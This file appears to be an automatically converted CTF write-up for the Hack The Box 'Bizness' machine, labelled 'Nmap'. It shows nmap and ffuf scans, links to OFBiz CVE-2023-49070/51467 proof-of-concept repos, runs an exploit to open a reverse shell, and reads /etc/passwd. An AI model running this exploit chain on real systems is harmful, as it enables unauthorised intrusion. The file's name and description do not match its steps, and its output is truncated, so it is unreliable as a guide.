---
id: challenge-nmap-0db7ce
name: Nmap (6d0119)
description: For this machine, its foothold is very simple. It is only necessary to pay attention to the use of a more comprehensive dictionary when using directory enumeration tools, otherwise sometimes we cannot find what we need. For privilege escalation, when we enumerate very large file directories, we must know the files and data we want. For the decryption part, it is mainly necessary to know the various common encoding formats, at least to be able to guess the possible options.
category: misc
triggers: [nmap, encoding, ctf 11]
tools: [nmap, ffuf, feroxbuster, wget, netcat, python, file, hashcat, john, cyberchef]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-a9b1a3717a30
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-a9b1a3717a30.json` (`TECH-1D57EBE4E68461EC`)
**Source validation:** `imported`

## When to use

- Nmap
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Bizness] └─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-16 18:09 AEST Nmap scan report for {target_ip} Host is up (0.41s latency). Not shown: 997 closed tcp ports (reset) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0) | ssh-hostkey: | 3072 3e:21:d5:dc:2e:61:eb:8f:a6:3b:24:2a:b7:1c:05:d3 (RSA) | 256 39:11:42:3f:0c:25:00:08:d7:2f:1b:51:e0:43:9d:85 (ECDSA) |_ 256

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Bizness] └─$ ffuf -u https://bizness.htb/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -fc 302 /'___\ /'___\ /'___\ /\ \__/ /\ \__/ __ __ /\ \__/ \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\ \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/ \ \_\ \ \_\ \ \____/ \ \_\ \/_/ \/_/ \/___/ \/_/ v2.1.0-dev ________________________________________________ :: Method : GET :: URL : https://bizness.htb/FUZZ :: Wordlist : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt :: Follow redirects : false :: Calibration : false :: Timeout : 10 :: Threads : 40 :: Matcher : Response status: 200-299,301,302,307,401,403,405,500 :: Filter : Response status: 302 ________________________________________________ control [Status: 200, Size: 34633, Words: 10468, Lines: 492, Duration: 1841ms] index.html [Status: 200, Size: 27200, Words: 9218, Lines: 523, Duration: 409ms] :: Progress:

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
/partymgr/control
/partymgr
/marketing/control
/marketing
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** https://github.com/jakabakos/Apache-OFBiz-Authentication-Bypass https://github.com/abdoghazy2015/ofbiz-CVE-2023-49070-RCE-POC This repo is a PoC with to exploit CVE-2023-51467 and CVE-2023-49070 preauth RCE vulnerabilities found in Apache OFBiz.

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
wget https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar

┌──(wither㉿localhost)-[~/Templates/htb-labs/Bizness/ofbiz-CVE-2023-49070-RCE-POC]
└─$ python3 exploit.py https://bizness.htb/ shell {target_ip}:443
Not Sure Worked or not

Remember to open your netcat to handle the reverse shell
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ofbiz@bizness:/opt/ofbiz$ cat /etc/passwd root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:

## Placeholders to review

`CVE`, `POC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
